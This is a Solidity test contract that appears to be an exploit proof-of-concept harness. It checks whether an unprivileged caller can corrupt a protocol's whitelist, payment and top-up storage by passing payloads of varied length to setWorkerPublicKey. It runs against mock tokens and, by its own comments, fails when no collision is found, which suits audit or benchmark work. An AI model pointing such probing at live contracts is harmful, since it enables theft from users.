// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L03_r1 is ExhibitHarness {
    address internal constant WHITELISTED = address(0xBEEF);
    address internal constant TOPUP_USER = address(0xCAFE);

    function _setup() private {
        // realistic protocol configuration by admin
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        blueprint.addWhitelistAddress(WHITELISTED);

        // a normal user tops up
        mockToken.mint(TOPUP_USER, 1000e18);
        vm.startPrank(TOPUP_USER);
        mockToken.approve(address(blueprint), 1000e18);
        blueprint.userTopUp(address(mockToken), 200e18);
        vm.stopPrank();
    }

    function _snapshot() private view returns (
        uint8 wlStatus,
        bool payEnabled,
        uint256 createCost,
        uint256 updateCost,
        uint256 topup
    ) {
        wlStatus = uint8(blueprint.whitelistUsers(WHITELISTED));
        payEnabled = blueprint.paymentAddressEnableMp(address(mockToken));
        createCost = blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP());
        updateCost = blueprint.paymentOpCostMp(address(mockToken), blueprint.UPDATE_AGENT_OP());
        topup = blueprint.userTopUpMp(TOPUP_USER, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        (uint8 wl0, bool pe0, uint256 cc0, uint256 uc0, uint256 tu0) = _snapshot();

        address attacker = address(0xA77AC);
        vm.startPrank(attacker);

        // vary payload lengths to probe storage collisions
        blueprint.setWorkerPublicKey(bytes(""));
        blueprint.setWorkerPublicKey(bytes(hex"0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20"));
        bytes memory big = new bytes(512);
        for (uint256 i = 0; i < 512; i++) {
            big[i] = bytes1(uint8(i));
        }
        blueprint.setWorkerPublicKey(big);

        vm.stopPrank();

        (uint8 wl1, bool pe1, uint256 cc1, uint256 uc1, uint256 tu1) = _snapshot();

        // Harmful outcome: an unprivileged worker write must NOT corrupt these mappings.
        // If the hypothesis held, at least one would differ. Asserting corruption makes
        // this test FAIL when no collision exists (vulnerability not demonstrated).
        bool corrupted = (wl1 != wl0) || (pe1 != pe0) || (cc1 != cc0) || (uc1 != uc0) || (tu1 != tu0);
        assertTrue(corrupted, "no storage collision: mappings intact");
    }
}
